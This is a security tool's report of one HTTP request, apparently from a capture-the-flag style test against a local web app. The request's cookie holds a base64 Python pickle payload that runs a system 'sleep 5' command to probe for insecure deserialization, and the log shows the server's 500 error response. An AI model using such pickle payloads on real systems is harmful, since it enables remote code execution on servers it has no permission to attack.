# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: inject_sleep_pickle_probe
- **Call ID**: 3KtOCicUz6sO8TF1PXeUgxBz0kL

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: bookmarks=gASVIgAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAdzbGVlcCA1lIWUUpQu; user=c5d5831d22424551a7a0ccd378939311
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
https: auto
method: GET
redirect-times: 0
regexp-match: (?i)error|exception|traceback|pickle|unpickling|flag
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32864/list
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32864/list)
[info] request packet (293 bytes):
GET /list HTTP/1.1
Host: 127.0.0.1:32864
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: bookmarks=gASVIgAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAdzbGVlcCA1lIWUUpQu; user=c5d5831d22424551a7a0ccd378939311


[info] remote 127.0.0.1:32864 is open
[info] dns: 158ns, connect: 418.026µs, server: 3.344651ms, total: 4.328621ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:293] saved to /home/djx/yakit-projects/temp/http-request-2761505628.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-236422633.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Sat, 12 Dec 2026 01:27:51 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching regexp pattern: (?i)error|exception|traceback|pickle|unpickling|flag
[info] regexp match:
   1 > HTTP/1.1 500 INTERNAL SERVER ERROR
                                     ^~~~~
   2 | Date: Sat, 12 Dec 2026 01:27:51 GMT
   3 | Server: Apache/2.4.67 (Debian)
   4 | Cache-Control: public, max-age=0

[info] regexp match:
  10 | 
  11 | <!doctype html>
  12 | <html lang=en>
  13 > <title>500 Internal Server Error</title>
                                   ^~~~~~      
  14 | <h1>Internal Server Error</h1>
  15 | <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
  16 | 

[info] regexp match:
  11 | <!doctype html>
  12 | <html lang=en>
  13 | <title>500 Internal Server Error</title>
  14 > <h1>Internal Server Error</h1>
                            ^~~~~~   
  15 | <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
  16 | 

[info] regexp match:
  12 | <html lang=en>
  13 | <title>500 Internal Server Error</title>
  14 | <h1>Internal Server Error</h1>
  15 > <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
                                              ^~~~~~                                                                                                                    
  16 | 

[info] regexp match:
  12 | <html lang=en>
  13 | <title>500 Internal Server Error</title>
  14 | <h1>Internal Server Error</h1>
  15 > <p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>
                                                                                                                                            ^~~~~~                      
  16 | 

``````````

## STDERR

(empty)
